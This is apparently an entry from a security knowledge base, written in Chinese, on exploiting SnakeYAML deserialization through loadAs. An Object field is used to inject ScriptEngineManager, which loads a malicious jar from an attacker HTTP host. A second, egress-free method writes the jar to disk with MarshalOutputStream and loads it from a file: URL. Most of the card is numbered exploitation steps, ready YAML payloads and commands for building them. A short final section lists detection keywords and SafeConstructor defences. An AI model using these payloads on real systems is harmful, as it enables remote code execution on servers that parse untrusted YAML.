---
id: web-java-deser-snakeyaml-loadas-object-field-no-egress-jar
title: SnakeYAML loadAs 指定具体类仍可打：Object 字段注入 ScriptEngineManager，不出网时原生流写 jar + file:// URLClassLoader 加载
type: scenario
domain: web
path: web/java/deserialization
technique: snakeyaml-loadas-object-field-injection-no-egress-jar
aliases:
- SnakeYAML loadAs 绕过类型限制
- loadAs Object 字段注入
- yaml loadAs 指定类
- SnakeYAML 不出网利用
- MarshalOutputStream 写 jar
- file:// URLClassLoader 加载 yaml-payload
tags:
- java
- snakeyaml
- yaml
- deserialization
- loadas
- scriptenginemanager
- urlclassloader
- spi
- no-egress
- file-write
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: 原文称 SnakeYAML 全版本受影响（截至 2022-08 成文；原文修复方案为 new SafeConstructor()）（原文标记）
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V811
  verified_at: '2026-11-15T11:04:58+08:00'
  notes: '已对照原文与41张截图核对：图37 loadAs(Person.class) 经 Address.ext(Object) 注入 ScriptEngineManager 弹计算器；图09-35 loadFromReader/getSingleData→getClassForNode→getConstructor→constructObject 递归构造 URL→URLClassLoader→ScriptEngineManager，图25-33 initEngines→ServiceLoader→getResources(META-INF/services/javax.script.ScriptEngineFactory)→Class.forName+newInstance 加载 artsploit.AwesomeScriptEngineFactory 全链一致；图40 生成 yaml.jar、图41 file:./yaml.jar 经 URLClassLoader 本地加载弹计算器；图36 SafeConstructor 对 !! 标签抛 could not determine a constructor。已修正正文一处 file: URL 表述（Windows 单斜杠）。dedup：tarzancms 卡为同 gadget 但入口/网络条件不同，loadAs Object 字段与不出网两阶段为本卡独有，dedup_review 成立；C3P0/JNDI 变体由既有 verified 卡覆盖（skip 理由成立）。原文无 CVE。未验证点：PoC 未在本机复跑。'
---

## 一句话结论

应用即使使用 `yaml.loadAs(yaml, 具体类.class)`（看似只反序列化到固定类型），只要该类型的字段链上存在 `Object` 类型字段（如 `Person.address.ext`），仍可在该字段写入 `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]` 完成 SPI 远程 jar 加载 RCE；目标不出网时，先用 `!!sun.rmi.server.MarshalOutputStream` 包装 `InflaterOutputStream`+`FileOutputStream` 把 zlib 压缩的 jar 写到本地，再用 `file:./yaml.jar` 的 URLClassLoader 加载，形成两阶段不出网利用。

## 原理

- `loadAs` 与 `load` 的唯一区别是传给 `loadFromReader` 的 type：`load` 传 `Object.class`，`loadAs` 传调用方指定的类。`getSingleData(type)` 只对根节点（或未显式带 tag 的节点）设置目标类型，YAML 文档内部显式写了 `!!类名`/`!<tag:yaml.org,2002:类名>` 的节点仍会走 `getClassForNode` → 反射取类 → `constructObject`，按标签实例化任意类并调用其构造方法/setter。因此 `loadAs` 不是安全边界，只是把“根节点类型”固定了。
- 具体落到示例：`Person` 有 `Address address`，`Address` 有 `Object ext`。`loadAs(str, Person.class)` 构造 `Person` 并反射设置 `address`，`address.ext` 是 Object 字段、可以接收任意对象，于是 ext 值节点上的 `!!javax.script.ScriptEngineManager [...]` 被正常实例化，类型检查不会拦。
- ScriptEngineManager 链：构造方法 `ScriptEngineManager(ClassLoader)` → `init(loader)` → `initEngines(loader)` → `ServiceLoader.load(ScriptEngineFactory.class, loader)`；`ServiceLoader.iterator()` 的 `hasNextService()` 用 `loader.getResources("META-INF/services/javax.script.ScriptEngineFactory")` 向攻击者 URL 取 SPI 配置，`nextService()` 再 `Class.forName(cn, false, loader).newInstance()`，恶意 `ScriptEngineFactory` 实现的构造方法/静态初始化即执行命令。SPI 注册的目的正是解决“payload 里直接写本地不存在的恶意类名会在本地取类时报 ClassNotFound”的问题：类名只出现在攻击者返回的配置文件中，加载器是攻击者的 URLClassLoader。
- 不出网两阶段：`!!sun.rmi.server.MarshalOutputStream` 是 `ObjectOutputStream` 子类，初始化写流头时调用底层流；底层 `InflaterOutputStream` 收到字节后按 `Inflater.input`（`!!binary` 提供的 zlib 压缩数据）解压并写进其包装的 `FileOutputStream`，路径由 `!!java.io.File ["Destpath"]` 指定。于是第一次 Yaml.load 就能把任意内容解压写到本地（如 `yaml.jar`）。第二次 Yaml.load 用 `!!java.net.URL ["file:./yaml.jar"]` 构造 URLClassLoader（Windows 用 `file:./yaml.jar`，Linux 用 `file://...`），SPI 机制从本地 jar 加载并实例化恶意 ScriptEngineFactory，全程无需出网。
- 边界：目标使用 `SafeConstructor`/2.x 安全默认值时，`!!` 全局标签被拒绝，两条链都不成立；`loadAs` 的类型若没有任何 Object 类型字段且不暴露 setter 注入面，也无法塞入带 tag 的对象；不出网链要求进程对目标路径有写权限，且 File URL 可被 URLClassLoader 打开。

## 触发条件

- 应用把不可信 YAML 交给默认构造器的 `Yaml.load`/`Yaml.loadAs`（未用 `SafeConstructor`、未限制全局标签）。
- 对 `loadAs` 场景：目标类（含嵌套字段）存在 `Object` 类型字段或可被反射赋值的 Object 属性。
- 出网形态要求目标可访问攻击者 HTTP 服务；不出网形态要求可向本地路径写文件，并且随后还有一次可触发的 Yaml.load（或同一入口能分两次提交）。
- classpath 含 SnakeYAML 且 JDK 未额外限制 URLClassLoader/远程类加载。

## 利用步骤

1. 出网打法：按 yaml-payload 项目编写实现 `javax.script.ScriptEngineFactory` 的恶意类，在其构造方法中执行命令；在 `META-INF/services/javax.script.ScriptEngineFactory` 写入该类全名，打包成 jar 放到攻击者 HTTP 根目录（如 `python -m http.server 9000`）。
2. 构造 loadAs payload，把 ScriptEngineManager 标签放进目标类的 Object 字段（示例为 `address.ext`）：
   `address: {ext: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1:9000/yaml-payload.jar"]]]]}`
3. 让应用执行 `yaml.loadAs(str, Person.class)`；服务端请求 `yaml-payload.jar` 并实例化 SPI 实现类，命令执行。
4. 不出网两阶段（第一阶段）：本地用 Deflater 压缩 yaml-payload.jar，把压缩字节 Base64 后填入 `!!binary`，构造
   `!!sun.rmi.server.MarshalOutputStream [!!java.util.zip.InflaterOutputStream [!!java.io.FileOutputStream [!!java.io.File ["Destpath"],false], !!java.util.zip.Inflater { input: !!binary <base64> },1048576]]`
   通过任意 Yaml.load 入口写到目标可写路径（如工作目录下 `yaml.jar`）。
5. 第二阶段：提交 `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["file:./yaml.jar"]]]]`（原文 Windows 用单斜杠 `file:./yaml.jar` 可直接加载，Linux 需 `file://` 形式），URLClassLoader 加载本地 jar 的 SPI 实现，命令执行。

## PoC

loadAs 指定具体类的注入形态（原文 Person/Address 示例，`Address.ext` 为 Object）：

```yaml
address: {ext: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://127.0.0.1:9000/yaml-payload.jar"]]]]}
```

```java
Yaml yaml = new Yaml();
yaml.loadAs(str, Person.class);   // Person 内含 Address address; Address 内含 Object ext
```

不出网第一阶段：写 jar（内容为 zlib 压缩后的 yaml-payload.jar 字节）：

```yaml
!!sun.rmi.server.MarshalOutputStream [!!java.util.zip.InflaterOutputStream [!!java.io.FileOutputStream [!!java.io.File ["Destpath"],false],!!java.util.zip.Inflater  { input: !!binary <zlib-compressed-base64> },1048576]]
```

生成压缩串可用：`cat yaml-payload.jar | openssl zlib | base64 -w 0`（或 Java Deflater 压缩后 Base64）。

不出网第二阶段：本地 jar 加载

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["file:./yaml.jar"]
  ]]
]
```

## 变体与关联

- 同 gadget 家族：[[web-java-deser-tarzancms-snakeyaml-scriptenginemanager-rce]]（load(ZipInputStream) 入口，完整 SPI 链说明）、[[web-java-deser-nacos-config-yaml-snakeyaml-yaml-payload-rce]]（配置中心投毒）、[[web-java-deserialization-dolphinscheduler-k8s-namespace-snakeyaml-loadas-rce]]（loadAs 拼接）、[[web-java-framework-spring-actuator-bootstrap-location-yaml-rce]]（远程 YAML 注入）。
- 同类 setter/JNDI 变体：[[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]（JdbcRowSetImpl、JndiRefForwardingDataSource 等）、[[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]（`!<tag:yaml.org,2002:...>` 绕过 `!!` 过滤 + C3P0 二次反序列化）。
- 不出网对照：[[web-java-deserialization-snakeyaml-loadas-blacklist-double-encode-file-xml]]（file:// 加载 multipart 临时 XML + MLet）、[[web-java-deser-fastjson-1268-autocloseable-expectclass-file-rw]]（Fastjson 下用同一 MarshalOutputStream 流链写文件）。
- 边界：`SafeConstructor`/SnakeYAML 2.x 默认安全构造器下两种形态均不成立；固定类型且无 Object 字段/无 setter 注入面时 loadAs 形态不成立。

## 检测与防御

- 检测：YAML 输入中出现 `!!`/`!<tag:yaml.org,2002:` 与 `ScriptEngineManager`、`URLClassLoader`、`java.net.URL`、`sun.rmi.server.MarshalOutputStream`、`InflaterOutputStream`、`FileOutputStream`、`java.io.File` 等类名；应用进程向自身目录/临时目录写 jar 类文件；随后出现对本地 `file:` URL 的类加载与 `META-INF/services/javax.script.ScriptEngineFactory` 访问。
- 防御：统一使用 `new Yaml(new SafeConstructor())` 或 SnakeYAML 2.x 默认安全模式；不要认为 `loadAs(具体类)` 安全，需同时禁止全局标签并做类型白名单；对 YAML 入口做严格的 tag/关键字拒绝与长度限制。
- 加固：限制应用写可执行内容目录与 URLClassLoader 使用；对 `Runtime.exec`/ProcessBuilder 及类加载行为做 RASP/EDR 监控。
